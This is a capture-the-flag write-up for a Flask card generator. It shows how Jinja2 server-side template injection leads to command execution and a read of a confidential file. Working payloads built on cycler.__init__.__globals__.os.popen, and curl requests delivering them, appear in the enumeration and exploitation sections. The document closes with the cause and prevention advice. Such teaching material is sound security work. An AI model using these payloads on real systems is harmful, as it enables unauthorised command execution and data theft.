# The Vibe Before Christmas — Write-up

## Challenge overview

The Vibe Before Christmas is a Flask application for generating personalised Christmas cards. The custom message is processed as a Jinja2 template on the server. This allows a player to progress from harmless template expressions to Python object access and read a confidential file containing the flag.

In archived request examples, `$TARGET` represents the challenge origin used during the event.

## Initial enumeration

Open the application and inspect the card-creation form. It offers three designs and the following fields:

- recipient name;
- sender name;
- custom message;
- delivery note.

The page also advertises three merge tags: `{{ recipient }}`, `{{ sender }}` and `{{ year }}`. This indicates that the message is processed by some kind of template engine. Create an ordinary card first to confirm that the preview functionality works.

The application's repeated references to a rushed, vibe-coded build also suggest checking for deployment mistakes. Request the standard crawler instructions:

```bash
curl $TARGET/robots.txt
```

The response discloses a build file:

```text
User-agent: *
Disallow: /Dockerfile

# TODO(helper-7): hide build files after the vibe check
```

Retrieve it:

```bash
curl $TARGET/Dockerfile
```

The downloaded file is a stale, deliberately exposed deployment recipe rather than the container's real Dockerfile. It does not reveal a confidential filename, but one environment value provides a useful filesystem lead:

```dockerfile
ENV VIBE_MODE=immaculate \
    NORTH_POLE_HOME=/opt/northpole
```

The decoy Dockerfile does not reveal the flag or its filename. It only gives the player a directory to investigate after exploiting the template injection.

## Discovering server-side expression evaluation

Enter the following text as the custom message:

```text
Workshop total: {{ 7 * 7 }}
```

Submit the form. The preview displays:

```text
Workshop total: 49
```

The server has evaluated the expression rather than displaying it literally. Syntax and common global objects can be used to identify Jinja2. For example, `{{ cycler }}` returns a representation of Jinja2's `Cycler` class.

The same behaviour can be reproduced with an HTTP request:

```bash
curl -s $TARGET/preview \
  --data-urlencode 'theme=evergreen' \
  --data-urlencode 'recipient=Rudolph' \
  --data-urlencode 'sender=Workshop' \
  --data-urlencode 'message={{ 7 * 7 }}' \
  --data-urlencode 'delivery=North Pole mail room'
```

The response contains `Workshop total` only if that text is included in the submitted message, and contains the evaluated value `49` for the probe above.

## Enumerating the disclosed server location

After reaching command execution through Jinja2, confirm the contents of the disclosed directory rather than assuming the full filename:

```jinja2
{{ cycler.__init__.__globals__.os.popen('ls -la /opt/northpole').read() }}
```

The rendered card lists `confidential_message.txt`.

## Exploiting Jinja2

Jinja2 makes helper objects such as `cycler` available as template globals. The `cycler` class's initialiser is a Python function. Its `__globals__` dictionary provides access to the module globals, including the imported `os` module. From there, a command can read the confidential file.

Use this payload as the custom message:

```jinja2
{{ cycler.__init__.__globals__.os.popen('cat /opt/northpole/confidential_message.txt').read() }}
```

For a reproducible request:

```bash
curl -s $TARGET/preview \
  --data-urlencode 'theme=evergreen' \
  --data-urlencode 'recipient=Rudolph' \
  --data-urlencode 'sender=Workshop' \
  --data-urlencode "message={{ cycler.__init__.__globals__.os.popen('cat /opt/northpole/confidential_message.txt').read() }}" \
  --data-urlencode 'delivery=North Pole mail room'
```

The rendered card contains the confidential message and the flag. The submitted value is intentionally omitted:

```text
CONFIDENTIAL — Workshop automation access token
[flag value intentionally omitted]
```

Submitting the value returned in the confidential message completed the challenge.

## Why the vulnerability exists

The `/preview` route calls Flask's `render_template_string` with the user's `message` value. A template engine is designed to interpret expressions and access objects, so treating untrusted input as template source creates server-side template injection. HTML escaping does not solve this issue because template evaluation happens before the resulting text is escaped for the outer page.

## Production prevention

In a production application, the message should always be passed to a fixed template as ordinary data. Merge tags should be implemented with an explicit allowlist and simple string replacement, or with a tightly constrained sandbox designed for that exact purpose. User input must never become Jinja2 template source. The service should also run with least-privileged filesystem permissions and without access to sensitive files or command execution capabilities.
